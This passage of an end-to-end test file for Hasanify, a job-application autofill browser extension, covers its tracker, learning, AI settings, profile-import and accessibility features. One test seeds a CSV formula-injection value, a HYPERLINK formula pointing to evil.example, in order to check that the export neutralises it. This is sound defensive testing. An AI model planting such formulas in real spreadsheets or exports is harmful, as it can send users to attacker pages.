  await page.evaluate(() => { window.asked = []; const send = chrome.runtime.sendMessage; chrome.runtime.sendMessage = (m) => { if (m.type === 'hasanify:changeApplication') window.asked.push(m.patch); return send.call(chrome.runtime, m); }; });
  await page.focus(box);
  for (const key of '03152027') { await page.keyboard.type(key); await sleep(60); }
  await eventually(async () => new Date((await appsBy(chrome, 'followUpAt'))['1']).toDateString(), 'Mon Mar 15 2027');
  await sleep(300);
  assert.equal(await at(), 'app-follow');
  assert.equal(await page.$('#appFollowups .follow'), null, 'nothing is due');
  await page.focus(list);
  for (let i = 0; i < 3; i++) await page.keyboard.press('ArrowDown'); // applied → interview → offer → rejected
  await eventually(async () => (await appsBy(chrome, 'status'))['1'], 'rejected');
  await sleep(300);
  assert.equal(await at(), 'app-status');
  assert.deepEqual((await appsBy(chrome, 'history'))['1'].map((h) => h.status), ['rejected'], 'on the way there it was never an offer');
  assert.deepEqual((await page.evaluate(() => window.asked)).map((p) => Object.keys(p)[0]), ['followUpAt', 'status']);
  // A slip in the year
  await page.focus(`${rowOf('2')} .app-follow`);
  await page.keyboard.type('03150027');
  await page.focus('#appSearch');
  await eventually(async () => new Date((await appsBy(chrome, 'followUpAt'))['2']).toDateString(), 'Mon Mar 15 2027');
  clean(page);
  await page.close();
});

it('tracker: the form for adding one opens with its button and closes with “Cancel”; what is added can be seen', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [null, APP('1', { status: 'interview' }), 'damaged', APP('2', { status: 'withdrawn' })] } });
  const page = await dashboard(chrome, '#applications'), open = () => page.$eval('#appAddForm', (e) => e.getClientRects().length > 0), names = () => page.$$eval('.app-co', (all) => all.map((e) => e.textContent));
  assert.equal(await open(), false);
  await click(page, '#appFilter button', 'Withdrawn');
  await eventually(names, ['Company 2']);
  await click(page, '#appFilter button', 'Interview');
  await set(page, '#appSearch', 'company');
  await eventually(names, ['Company 1']);
  await page.click('#appAddBtn');
  assert.equal(await open(), true);
  await page.keyboard.type('   ');
  await page.keyboard.press('Enter');
  await says(page, '#toast.error', /company/i);
  assert.equal(await open(), true);
  await page.click('#appAddCancel');
  assert.equal(await open(), false);
  await page.click('#appAddBtn');
  await set(page, '#appAddForm [name=company]', 'Newco');
  await page.keyboard.press('Enter');
  await eventually(names, ['Newco', 'Company 1', 'Company 2'], 'under this filter it would not be seen');
  assert.deepEqual([await open(), await filterOf(page), await value(page, '#appSearch')], [false, 'all', '']);
  clean(page);
  await page.close();
});

it('tracker: company, role, link and date of an application can be corrected', async (chrome) => {
  const day = (n) => Date.now() - n * 86400000;
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1', { company: '', title: 'Careers', appliedAt: day(0) }), APP('2', { appliedAt: day(1) })] } });
  const page = await dashboard(chrome, '#applications'), row = '.app-row:has(.app-notes)', box = (field) => `${row} [data-field="${field}"]`, first = async () => { const a = (await stored(chrome, 'applications')).find((x) => x.id === '1'); return [a.company, a.title, a.url, new Date(a.appliedAt).toDateString()]; };
  await page.click('.app-row:first-child [data-act="notes"]');
  await set(page, box('company'), ' Northpeak ');
  await set(page, box('title'), 'Data Analyst');
  await chrome.send(LOG(1)); // meanwhile another one is sent
  await page.keyboard.type(' II');
  await set(page, box('url'), 'northpeak.example/jobs/7');
  await page.focus(box('appliedAt'));
  await page.keyboard.type('12012026');
  await eventually(first, ['Northpeak', 'Data Analyst II', 'https://northpeak.example/jobs/7', 'Tue Dec 01 2026']);
  await eventually(() => page.$$eval('.app-row', (all) => all.map((r) => `${r.querySelector('.app-co').textContent} ${r.querySelector('.app-date').textContent}`).at(-1)), 'Northpeak Dec 1');
  assert.equal(await page.evaluate(() => document.activeElement.dataset.field), 'appliedAt', 'the row moved, and the keyboard with it');
  await set(page, `${row} textarea`, 'Dana called');
  await page.close();
  await eventually(async () => (await appsBy(chrome, 'notes'))['1'], 'Dana called');
  assert.deepEqual(await first(), ['Northpeak', 'Data Analyst II', 'https://northpeak.example/jobs/7', 'Tue Dec 01 2026']);
});

it('tracker: 1,500 applications are searched without the page standing still', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': Array.from({ length: 1500 }, (_, i) => APP(`n${i}`, { company: `Company ${i}`, appliedAt: Date.now() - i * 60000 })) } });
  const page = await dashboard(chrome, '#applications'), names = () => page.$$eval('.app-co', (all) => all.length);
  assert.equal(await names(), 100);
  await says(page, '#appCount', /1500 of 1500/);
  await page.click('#appMore');
  assert.equal(await names(), 200);
  const slowest = await page.evaluate(async () => {
    const s = document.querySelector('#appSearch'), costs = [];
    for (const words of ['c', 'co', 'comp', 'company 14']) {
      const t = performance.now();
      s.value = words;
      s.dispatchEvent(new Event('input', { bubbles: true }));
      document.body.offsetHeight;
      costs.push(performance.now() - t);
      await new Promise((go) => setTimeout(go, 40));
    }
    return Math.max(...costs);
  });
  assert.ok(slowest < 100, `one letter took ${Math.round(slowest)} ms`);
  await says(page, '#appCount', /^111 of 1500$/);
  assert.equal(await names(), 100);
  await page.click('#appMore');
  assert.equal(await names(), 111);
  assert.equal(await page.$eval('#appMore', (e) => e.checkVisibility()), false);
  clean(page);
  await page.close();
});

it('tracker: every week begins on a Monday, also when the clocks have changed', async (chrome) => {
  // Wednesday, 18 March 2026 in New York: the clocks went forward on Sunday the 8th.
  const late = new Date('2026-03-01T23:30:00-05:00').getTime();
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1', { appliedAt: late, savedAt: late })] } });
  const page = await dashboard(chrome);
  await page.emulateTimezone('America/New_York');
  await page.evaluateOnNewDocument((now) => { const Real = Date, from = Real.now(); globalThis.Date = class extends Real { constructor(...a) { if (a.length) super(...a); else super(now + Real.now() - from); } static now() { return now + Real.now() - from; } }; }, new Date('2026-03-18T12:00:00-04:00').getTime());
  await page.reload();
  await eventually(() => page.$$eval('.wk-d', (all) => all.map((e) => e.textContent)), ['Jan 26', 'Feb 2', 'Feb 9', 'Feb 16', 'Feb 23', 'Mar 2', 'Mar 9', 'this wk']);
  assert.deepEqual(await page.$$eval('.wk-n', (all) => all.map((e) => e.textContent)), ['', '', '', '', '1', '', '', ''], 'sent on the Sunday of the week from Feb 23');
  await page.close();
});

it('dashboard: the list at the side marks the section that was chosen, also a short one', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [], education: [], links: { other: [] } } });
  const page = await dashboard(chrome);
  for (const link of await page.$$('#nav a')) {
    const name = await link.evaluate((a) => { a.click(); return a.textContent.trim(); });
    await eventually(() => page.$eval('#nav a.active', (a) => a.textContent.trim()), name);
  }
  clean(page);
  await page.close();
});

it('dashboard: a link to the AI profile builder ends there, however many applications are above it', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': Array.from({ length: 60 }, (_, i) => APP(`n${i}`)) } });
  const page = await dashboard(chrome, '#ai');
  const top = await page.$eval('#ai', (e) => Math.round(e.getBoundingClientRect().top));
  assert.ok(Math.abs(top) < 100, `${top} px off`);
  await page.close();
});

it('tracker: the table for Excel has no formulas in it, whatever a job page called itself', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1', { company: '=HYPERLINK("https://evil.example","Open")', title: '+1 Engineer "Lead"', notes: '@SUM(A1)\n- call back' })] } });
  const page = await dashboard(chrome, '#applications');
  await poll(() => page.$('.app-row'));
  await page.evaluate(() => { window.blobs = []; const made = URL.createObjectURL; URL.createObjectURL = (b) => { window.blobs.push(b); return made.call(URL, b); }; });
  await click(page, '#appExportBtn');
  const csv = await poll(() => page.evaluate(async () => (window.blobs[0] ? window.blobs[0].text() : '')));
  const cells = [...csv.split('\r\n').slice(1).join('\r\n').matchAll(/"((?:[^"]|"")*)"/g)].map((m) => m[1].replace(/""/g, '"'));
  assert.ok(cells.length >= 7, csv);
  assert.deepEqual(cells.filter((c) => /^[=+\-@\t\r]/.test(c)), []);
  assert.ok(cells.some((c) => c.includes('1 Engineer "Lead"')), 'the words themselves must stay readable');
  await page.close();
});

// ── The dashboard: learning, AI ──

const MISSED = (question, more = {}) => ({ question, count: 2, firstSeen: 1, lastSeen: Date.now(), hosts: ['jobs.example.com'], reason: 'No answer', required: true, learned: false, ...more });

it('learning: a missed question is answered here and used on the next application, another one is ignored for good', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.missed': { 'what is your favourite colour': MISSED('What is your favourite colour?'), 'which is your best painting': MISSED('Which is your best painting?') } } });
  const page = await dashboard(chrome, '#learning'), card = (words) => `.missed:has(b):nth-child(${words})`;
  await poll(() => page.$('.missed'));
  const open = (words) => page.evaluate((w) => [...document.querySelectorAll('.missed')].find((c) => c.textContent.includes(w)).querySelector('.missed-actions button').click(), words);
  await open('colour');
  await page.waitForSelector('.missed-answer textarea');
  await page.focus('.missed-answer textarea');
  await page.keyboard.type('Gre');
  // Another page misses a question while the answer is being written
  await chrome.send({ type: 'hasanify:recordMissed', host: 'jobs.example.com', items: [{ key: 'do you like rain', question: 'Do you like rain?', reason: 'No answer', required: false }] });
  await eventually(() => page.$$eval('.missed', (all) => all.length), 3);
  await page.keyboard.type('en');
  assert.equal(await value(page, '.missed-answer textarea'), 'Green');
  await click(page, '.missed-answer [data-save]');
  await eventually(() => page.$$eval('.missed b', (all) => all.map((b) => b.textContent).sort()), ['Do you like rain?', 'Which is your best painting?']);
  await click(page, '.missed:has(b) .missed-actions button:nth-child(2)');
  await eventually(() => page.$$eval('.missed', (all) => all.length), 1);
  const tab = await chrome.open({ url: 'https://jobs.example.com/5', html: plain('Painter', FORM(COLOUR)), keep: true });
  await tab.fill();
  assert.equal((await tab.answers()).q, 'Green');
  await tab.close();
  await says(page, '#learnStats', /1 learned answer/);
  clean(page);
  await page.close();
});

/** Storing the profile fails until the returned function is called, as on a full disk. */
const breakSaving = async (chrome) => {
  await chrome.background(() => { const { local } = chrome.storage, set = local.set; local.set = (items) => ('hasanify.profile' in items ? Promise.reject(new Error('no space')) : set.call(local, items)); self.repair = () => { local.set = set; }; });
  return () => chrome.background(() => self.repair());
};
const LEARNED = (question, answer, site, more = {}) => ({ question, answer, isRegex: false, source: 'learned', key: question.toLowerCase().replace(/\W+/g, ' ').trim(), kind: 'text', learnedFrom: site, updatedAt: 1, ctx: { site, seniority: '', remote: '', country: '' }, ...more });
const CATS = 'How many cats do you have?', RAIN = 'Do you like rain?';

it('learning: answers that differ from site to site are shown, and changed together', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [LEARNED(CATS, 'five', 'boards.greenhouse.io'), LEARNED(RAIN, 'Yes', 'jobs.lever.co'), LEARNED(CATS, 'eleven', 'jobs.lever.co')] }, storage: { 'hasanify.missed': { 'how many cats do you have': MISSED(CATS) } } });
  const page = await dashboard(chrome, '#learning');
  await click(page, '#missedFilter [data-filter="learned"]');
  await click(page, '.missed button', 'Edit answer');
  await says(page, '.missed-answer', /five.*boards\.greenhouse\.io.*eleven.*jobs\.lever\.co/);
  await set(page, '.missed-answer textarea', 'three');
  await click(page, '.missed-answer [data-save]');
  await eventually(async () => (await profileOf(chrome)).customAnswers.map((c) => c.answer), ['three', 'Yes', 'three']);
  await click(page, '.missed button', 'Edit answer');
  assert.doesNotMatch(await text(page, '.missed-answer'), /greenhouse|lever/, 'now there is one answer');
  clean(page);
  await page.close();
});

it('learning: “saved” is said when it is saved, and the answer stays in its box until then', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [{ question: 'do you like rain', answer: 'No' }] }, storage: { 'hasanify.missed': { 'how many cats do you have': MISSED(CATS), 'do you like rain': MISSED(RAIN, { count: 1 }) } } });
  const page = await dashboard(chrome, '#learning');
  for (const [filter, button, words, want] of [['open', 'Add answer', 'five', ['No', 'five']], ['learned', 'Edit answer', 'Yes', ['Yes', 'five']]]) {
    const repair = await breakSaving(chrome);
    await click(page, `#missedFilter [data-filter="${filter}"]`);
    await click(page, '.missed:last-child button', button);
    await set(page, '.missed-answer textarea', words);
    await click(page, '.missed-answer [data-save]');
    await says(page, '#toast.error', /try again|tries again|isn’t saved/i);
    assert.equal(await value(page, '.missed-answer textarea'), words);
    await repair();
    await click(page, '.missed-answer [data-save]');
    await says(page, '#toast', /Answer saved/);
    await eventually(async () => (await profileOf(chrome)).customAnswers.map((c) => c.answer), want);
    assert.equal(await page.$('.missed-answer'), null);
  }
  clean(page);
  await page.close();
});

it('learning: a question whose answer is removed is open again', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [LEARNED(CATS, 'five', 'jobs.lever.co')] }, storage: { 'hasanify.missed': { 'how many cats do you have': MISSED(CATS, { learned: true }) } } });
  const page = await dashboard(chrome, '#learning');
  await eventually(() => page.$$eval('.missed', (all) => all.length), 0);
  await click(page, `${entry('customAnswers', 1)} [data-remove]`);
  await says(page, '#missedList', /How many cats.*Add answer/);
  await click(page, '#toast button');
  await eventually(() => page.$$eval('.missed', (all) => all.length), 0);
  clean(page);
  await page.close();
});

it('learning: an ignored question comes back with “Undo”, and later from “Ignored”', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.missed': { 'how many cats do you have': MISSED(CATS, { count: 7 }), 'which is your best painting': MISSED('Which is your best painting?') }, 'hasanify.missedIgnored': ['do you like rain'] } });
  const page = await dashboard(chrome, '#learning'), all = () => page.$$eval('.missed', (rows) => rows.map((r) => `${r.querySelector('.missed-count').textContent} ${r.querySelector('b').textContent}`));
  const both = ['7× How many cats do you have?', '2× Which is your best painting?'], rain = { type: 'hasanify:recordMissed', host: 'jobs.example.com', items: [{ key: 'do you like rain', question: RAIN, reason: 'No answer', required: false }] };
  await eventually(all, both);
  await page.focus('.missed:first-child .missed-actions button:nth-child(2)');
  await page.keyboard.press('Enter');
  await says(page, '#toast', /ignored.*undo/i);
  await eventually(all, both.slice(1));
  await page.keyboard.press('Enter'); // the keyboard is on "Undo"
  await eventually(all, both, 'as it was');
  await click(page, '.missed button', 'Ignore');
  await eventually(all, both.slice(1));
  await chrome.send({ ...rain, items: [...rain.items, { key: 'how many cats do you have', question: CATS, reason: 'No answer', required: true }] });
  await sleep(300);
  assert.deepEqual(await all(), both.slice(1), 'what is ignored is not recorded');
  await click(page, '#missedFilter [data-filter="ignored"]');
  await says(page, '#missedList', /How many cats do you have\?.*Track again.*Do you like rain.*Track again/);
  assert.doesNotMatch(await text(page, '#missedList'), /Add answer|undefined|NaN/);
  await click(page, '.missed button', 'Track again');
  await click(page, '.missed:last-child button', 'Track again');
  await says(page, '#missedList', /^$/);
  await click(page, '#missedFilter [data-filter="open"]');
  await eventually(all, both);
  await chrome.send(rain);
  await eventually(all, [...both, '1× Do you like rain?']);
  clean(page);
  await page.close();
});

it('settings: the result of testing the AI connection stands beside the AI settings', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome, '#settings');
  assert.deepEqual(await page.evaluate(() => { const ids = [...document.querySelectorAll('[id]')].map((e) => e.id); return ids.filter((id, i) => ids.indexOf(id) !== i); }), [], 'ids used twice');
  await poll(() => page.$eval('#aiProvider', (s) => s.options.length));
  await page.select('#aiProvider', 'custom');
  await set(page, '#aiBaseUrl', 'http://127.0.0.1:9/v1');
  await set(page, '#aiModel', 'any');
  await click(page, '#aiTest');
  await says(page, '#aiConfig', /✕/);
  assert.equal(await page.$eval('.ai-card .ai-status', (e) => e.textContent), '');
  await page.close();
});

it('settings: a key belongs to its provider, and what was typed stays when the AI is switched on', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome, '#settings'), typed = () => page.$$eval('#aiProvider, #aiModel, #aiKey', (all) => all.map((e) => e.value)), box = () => page.$eval('#aiKey', (e) => e.placeholder);
  await poll(() => page.$eval('#aiProvider', (s) => s.options.length));
  await page.select('#aiProvider', 'gemini');
  await set(page, '#aiKey', 'AIza-just-pasted-0009');
  await set(page, '#aiModel', 'gemini-2.5-pro');
  await click(page, '[data-setting="aiAssist"]');
  await eventually(async () => (await stored(chrome, 'settings')).aiAssist, true);
  await says(page, '#aiKeyStatus', /Not in use yet/);
  await sleep(200);
  assert.deepEqual(await typed(), ['gemini', 'gemini-2.5-pro', 'AIza-just-pasted-0009']);
  await click(page, '#aiSave');
  await says(page, '#aiKeyStatus', /Ready.*Gemini/);
  assert.match(await box(), /Saved key …0009/);
  for (const other of ['anthropic', 'openai', 'custom']) {
    await page.select('#aiProvider', other);
    assert.doesNotMatch(await box(), /Saved|0009/, other);
    assert.equal(await page.$eval('#aiClearKey', (e) => e.checkVisibility()), false, other);
    assert.doesNotMatch(await text(page, '#aiKeyStatus'), /Ready/, other);
  }
  await page.select('#aiProvider', 'gemini');
  assert.match(await box(), /Saved key …0009/);
  assert.deepEqual(await typed(), ['gemini', 'gemini-2.5-pro', '']);
  await click(page, '#aiClearKey');
  await says(page, '#aiKeyStatus', /key.*Save/);
  assert.doesNotMatch(await box(), /0009/);
  clean(page);
  await page.close();
});

it('settings: what is written in the AI settings while they are still being saved stays', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome, '#settings');
  await poll(() => page.$eval('#aiProvider', (s) => s.options.length));
  await page.select('#aiProvider', 'openai');
  await set(page, '#aiKey', 'sk-proj-just-pasted-0009');
  await page.evaluate(() => { const { runtime } = chrome, ask = runtime.sendMessage.bind(runtime); runtime.sendMessage = async (msg) => { const res = await ask(msg); if (msg.type === 'hasanify:aiSaveConfig') await new Promise((ok) => { setTimeout(ok, 1500); }); return res; }; }); // the worker takes its time
  await click(page, '#aiSave');
  await page.select('#aiProvider', 'custom');
  await set(page, '#aiBaseUrl', 'http://localhost:11434/v1');
  await set(page, '#aiModel', 'llama');
  await says(page, '#toast', /AI settings saved/);
  assert.deepEqual(await page.$$eval('#aiProvider, #aiModel, #aiBaseUrl', (all) => all.map((e) => e.value)), ['custom', 'llama', 'http://localhost:11434/v1']);
  assert.equal(await page.$eval('#aiBaseUrl', (e) => e.checkVisibility()), true);
  await says(page, '#aiKeyStatus', /Not in use yet/);
  assert.equal((await stored(chrome, 'ai')).provider, 'openai');
  clean(page);
  await page.close();
});

it('settings: a switch changes only itself', async (chrome) => {
  await chrome.reset({ settings: { dailyGoal: 12 } });
  const page = await dashboard(chrome, '#settings');
  await chrome.send({ type: 'hasanify:changeSettings', patch: { dailyGoal: 30 } });
  await click(page, '[data-setting="highlightFields"]');
  await click(page, '[data-choice="resumeMode"] input[value="ask"]');
  await eventually(async () => { const s = await stored(chrome, 'settings'); return [s.dailyGoal, s.highlightFields, s.resumeMode]; }, [30, false, 'ask']);
  clean(page);
  await page.close();
});

it('AI profile builder: importing keeps the learned answers, the resume, and what changed elsewhere meanwhile', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [{ question: 'What is your favourite colour?', answer: 'Green', source: 'learned', key: 'what is your favourite colour', updatedAt: 1 }, { question: 'why do you want to work', answer: 'Old words' }] } });
  const page = await dashboard(chrome, '#ai');
  const reply = { schemaVersion: 1, personal: { firstName: 'Jordan', lastName: 'Testwell-Smith', email: 'jordan@example.com' }, screening: { onsite: 'Yes', onsiteDays: 3, travel: 'true', convicted: 'no', dismissed: null }, preferences: { currentSalary: 98000 }, customAnswers: [{ question: 'why do you want to work', answer: 'New words' }, { question: 'greatest strength', answer: 'Patience' }] };
  await page.$eval('#aiPaste', (t, v) => { t.value = v; }, `Here is your Hasanify profile:\n\`\`\`json\n${JSON.stringify(reply)}\n\`\`\``);
  await click(page, '#aiCheck');
  await says(page, '#aiPreviewTitle', /Testwell-Smith/);
  const base = await profileOf(chrome), other = structuredClone(base);
  other.personal.address.city = 'Dallas';
  await chrome.send({ type: 'hasanify:saveProfile', profile: other, base });
  await click(page, '#aiImport');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.lastName, p.personal.address.city, p.documents.resume?.fileName, p.customAnswers.map((c) => `${c.question} ${c.answer}`).sort()]; },
    ['Testwell-Smith', 'Dallas', RESUME.fileName, ['What is your favourite colour? Green', 'greatest strength Patience', 'why do you want to work New words']]);
  const { screening, preferences } = await profileOf(chrome);
  assert.deepEqual([screening.onsite, screening.onsiteDays, screening.travel, screening.convicted, screening.dismissed, preferences.currentSalary], [true, '3', true, false, null, '98000'], 'the common questions');
  await page.close();
});

const REPLY = (profile) => `Here is your Hasanify profile:\n\`\`\`json\n${JSON.stringify({ schemaVersion: 1, ...profile })}\n\`\`\``;
/** Paste it into the AI profile builder and look at the preview. */
const check = async (page, words) => { await page.$eval('#aiPaste', (t, v) => { t.value = v; }, words); await click(page, '#aiCheck'); };

it('AI profile builder: the prompt leaves out what an AI is never told, and pasted back it is no reply', async (chrome) => {
  await chrome.reset({ profile: { screening: { onsite: true, convicted: false, relatives: false }, diversity: { gender: 'Female', race: 'Asian' }, customAnswers: [{ question: 'Which ethnic group best describes you?', answer: 'Kashmiri', source: 'learned', key: 'x', updatedAt: 1 }, { question: 'Have you ever been convicted of a crime?', answer: 'It was a parking ticket' }, { question: 'greatest strength', answer: 'Patience' }, { question: 'Please explain', answer: 'My cousin works there', source: 'learned', key: 'please explain', updatedAt: 1, under: { question: 'Do you know anybody here?', answer: 'Yes' } }] } });
  const page = await dashboard(chrome, '#ai'), prompt = await page.$eval('#aiPrompt', (e) => e.textContent), [, mine] = /My current Hasanify profile[^]*?```json\n([^]*?)\n```/.exec(prompt);
  const p = JSON.parse(mine);
  assert.deepEqual([p.personal.firstName, p.screening.onsite, p.customAnswers.map((c) => c.answer)], ['Jordan', true, ['Patience']]);
  assert.doesNotMatch(mine, /Female|Asian|Kashmiri|parking|convicted|relatives|dataUrl/);
  assert.match(prompt, /answered.*(relatives|convicted).*don.t ask/i, 'the AI has to know that there is an answer already');
  assert.doesNotMatch(prompt, /target country/, 'the dashboard asks about the country the applicant lives in');
  await check(page, prompt);
  await says(page, '#aiStatus', /this is the prompt/i);
  assert.equal(await shown(page, '#aiPreview'), false);
  await check(page, 'I still need your phone number. What is it?');
  await says(page, '#aiStatus', /no profile/i);
  clean(page);
  await page.close();
});

const HISTORY = '<h3>Work experience</h3><label for="wc">Company</label><input id="wc" name="wc"><label for="wt">Job title</label><input id="wt" name="wt"><label for="ws">Start date</label><input id="ws" name="ws" placeholder="MM/YYYY">';
it('AI profile builder: a reply made from one resume adds and updates, the preview names the rest, and nothing the reply leaves out is lost', async (chrome) => {
  const learned = { question: 'What is your favourite colour?', answer: 'Green', source: 'learned', key: 'what is your favourite colour', updatedAt: 1 };
  await chrome.reset({ profile: { customAnswers: [learned] } });
  const page = await dashboard(chrome, '#ai'), titles = async () => (await profileOf(chrome)).experience.map((e) => e.title);
  const reply = REPLY({
    personal: { firstName: 'Jordan', middleName: 'N/A', phone: '5125550199', email: 'jordan@example.com' }, hobbies: ['Chess'],
    experience: [{ company: 'Northwind Analytics', title: 'Lead Data Analyst', startDate: 'March 2021', endDate: 'Present' }, { company: 'Fabrikam', title: 'Trainee', startDate: '2017-01', endDate: '2018' }],
    skills: { technical: ['SQL', 'Excel'] }, customAnswers: [{ question: 'start date', answer: 'Two weeks after an offer' }, { question: 'company', answer: 'I like companies that care' }, { question: 'greatest strength', answer: 'Patience' }],
  });
  await check(page, reply);
  await says(page, '#aiPreviewTitle', /^Jordan Testwell — ready to import$/);
  const notes = await text(page, '#aiNotes');
  for (const want of [/end date of job 2 at Fabrikam \(“2018”: the month is missing\)/, /Data Analyst at Contoso Retail/, /phone \(“5125550143” → 5125550199\)/, /“greatest strength”/, /“start date” · “company”/, /hobbies/, /middle name \(“N\/A”\)/, /“March 2021” → 2021-03/]) assert.match(notes, want);
  await click(page, '#aiImport');
  await eventually(titles, ['Lead Data Analyst', 'Data Analyst', 'Trainee'], 'a job the reply doesn’t mention');
  const p = await profileOf(chrome);
  assert.deepEqual([p.personal.middleName, p.personal.phone, p.experience[0].current, p.skills.technical, p.customAnswers.map((c) => c.answer)], ['Lee', '5125550199', true, ['SQL', 'Excel', 'Python', 'Tableau', 'dbt'], ['Green', 'Patience']]);
  await says(page, '#toast', /imported/i);
  const tab = await chrome.open({ url: 'https://jobs.example.com/8', html: plain('Analyst', FORM(HISTORY)), keep: true });
  await tab.fill();
  const { wc, wt, ws } = await tab.answers();
  assert.deepEqual([wc, wt, ws], ['Northwind Analytics', 'Lead Data Analyst', '03/2021']);
  await tab.close();
  // Only when the applicant says so
  await check(page, reply);
  assert.equal(await value(page, '#aiNotes input'), false, 'nothing is ticked for them');
  await click(page, '#aiNotes input');
  const repair = await breakSaving(chrome);
  await click(page, '#aiImport');
  await says(page, '.ai-card .ai-status', /couldn’t be saved.*try again/i);
  await repair();
  await click(page, '#aiImport');
  await eventually(titles, ['Lead Data Analyst', 'Trainee']);
  // "Undo" takes back the import, and nothing else
  await says(page, '#toast', /imported.*undo/i);
  await chrome.send({ type: 'hasanify:learnAnswer', question: RAIN, answer: 'Yes', kind: 'text', host: 'jobs.example.com' });
  await click(page, '#toast button');
  await eventually(titles, ['Lead Data Analyst', 'Data Analyst', 'Trainee']);
  await eventually(async () => (await profileOf(chrome)).customAnswers.map((c) => c.answer), ['Green', 'Patience', 'Yes']);
  await eventually(() => page.$$eval('[data-list="experience"] [data-field="title"]', (all) => all.map((e) => e.value)), ['Lead Data Analyst', 'Data Analyst', 'Trainee']);
  clean(page);
  await page.close();
});

it('AI profile builder: without a name and an address nothing is called ready', async (chrome) => {
  await chrome.reset({ profile: { personal: { firstName: '', lastName: '', email: '' }, education: [] } });
  const page = await dashboard(chrome, '#ai');
  await check(page, REPLY({ personal: { phone: '5125550143' }, education: [{ school: 'Lakeside College', degree: "Bachelor's", startDate: '2023-09', endDate: '2027-05', current: true }] }));
  await says(page, '#aiPreviewTitle', /not complete/i);
  await says(page, '#aiPreviewSub', /name.*email/i);
  await click(page, '#aiImport');
  await eventually(async () => (await profileOf(chrome)).education.map((e) => [e.school, e.endDate, e.current]), [['Lakeside College', '2027-05', true]], 'the date a student expects to finish');
  clean(page);
  await page.close();
});

// ── The dashboard: with a screen reader, in poor light, in a narrow window ──

/** Something in every list, and everything open that can be opened. */
const everything = async (chrome, options) => {
  const now = Date.now(), DAY = 86400000, long = 'Fabrikam Health and Wellness Group International';
  const page = (i, more = {}) => ({ id: `p${i}`, ats: 'Greenhouse', at: now, filled: 10, corrected: 1, missed: i, differed: 1, submitted: true, ...more });
  await chrome.reset({
    settings: { aiAssist: true },
    profile: {
      skills: { spokenLanguages: [{ language: 'English', proficiency: 'Native' }] }, links: { other: [{ label: 'Blog', url: 'https://blog.example.com/jordan' }] },
      customAnswers: [{ question: 'why do you want to work', answer: 'Because.', isRegex: false }, LEARNED('What is your favourite colour?', 'Green', 'jobs.lever.co')],
    },
    storage: {
      'hasanify.applications': [APP('1', { company: long, title: 'Senior Data Analyst, Growth & Retention (Remote)', notes: 'Dana calls on Monday', followUpAt: now - DAY }), ...['saved', 'interview', 'offer', 'rejected', 'withdrawn'].map((status, i) => APP(String(i + 2), { status, savedAt: now - i * DAY, appliedAt: status === 'saved' ? undefined : now - i * DAY }))],
      'hasanify.missed': { 'which is your best painting': MISSED('Which is your best painting?'), 'do you like rain': MISSED(RAIN, { hosts: ['careers.fabrikam-health-and-wellness-group.example.com'] }), 'what is your favourite colour': MISSED('What is your favourite colour?') },
      'hasanify.siteStats': { 'careers.fabrikam-health-and-wellness-group.example.com': { pages: [page(0), page(1)], lastAt: now }, 'jobs.lever.co': { pages: [page(9, { ats: 'Lever' })], lastAt: now } },
    },
  });
  const tab = await dashboard(chrome, '', options);
  await check(tab, REPLY({ personal: { firstName: 'Jordan', lastName: 'Testwell', email: 'jordan@example.com' }, experience: [{ company: long, title: 'Head of Data', startDate: '2019-03', current: true }] }));
  await click(tab, '#appAddBtn');
  await click(tab, '[data-act="notes"]');
  await click(tab, '.missed-actions .btn', 'Add answer');
  await tab.select('#aiProvider', 'custom');
  await click(tab, '#expandPrompt');
  await says(tab, '#aiPreviewTitle', /ready/);
  return tab;
};

it('dashboard: everything that can be pressed or written in says what it is', async (chrome) => {
  const page = await everything(chrome), all = [];
  const walk = (node, around) => { all.push({ ...node, around }); for (const child of node.children ?? []) walk(child, [...around, node.name]); };
  walk(await page.accessibility.snapshot({ interestingOnly: false }), []);
  const USED = /^(button|checkbox|switch|radio|textbox|searchbox|combobox|listbox|spinbutton|slider|link|Date|DateTime|InputTime)$/i;
  const used = all.filter((n) => USED.test(n.role));
  assert.ok(used.length > 150, `${used.length} are not all`);
  assert.deepEqual(used.filter((n) => !n.name?.trim()).map((n) => [n.role, n.value ?? n.checked, n.around.filter(Boolean).at(-1)]), []);
  assert.deepEqual(await page.$$eval('input:not([type="file"]), select, textarea', (boxes) => boxes.filter((e) => !e.labels.length && !e.ariaLabel).map((e) => e.placeholder || e.outerHTML)), [], 'a hint that goes away when something is written is no name');
  // Called the same, they are told apart by what they belong to: every “Yes” by its question, every “Remove” by its entry
  const called = used.map((n) => [...n.around, n.name].filter(Boolean).slice(1).join(' › '));
  assert.deepEqual([...new Set(called.filter((c, i) => called.indexOf(c) !== i))], []);
  assert.ok(called.includes('Work authorization › Will you now or in the future require visa sponsorship? › Yes'), called.slice(0, 40).join('\n'));
  clean(page);
  await page.close();
});

it('dashboard: every text can be read, small and pale ones, too', async (chrome) => {
  const page = await everything(chrome);
  await page.emulateMediaFeatures([{ name: 'prefers-reduced-motion', value: 'reduce' }]); // no colour on its way to another
  assert.deepEqual(await page.evaluate(() => {
    const rgb = (s) => s.match(/[\d.]+/g).map(Number), part = (v) => (v / 255 <= 0.04045 ? v / 255 / 12.92 : ((v / 255 + 0.055) / 1.055) ** 2.4);
    const light = ([r, g, b]) => 0.2126 * part(r) + 0.7152 * part(g) + 0.0722 * part(b);
    const behind = (el) => { for (let e = el; e; e = e.parentElement) { const c = rgb(getComputedStyle(e).backgroundColor); if ((c[3] ?? 1) > 0.5) return c; } return [255, 255, 255]; };
    const pale = new Set();
    const look = (el, pseudo, words) => {
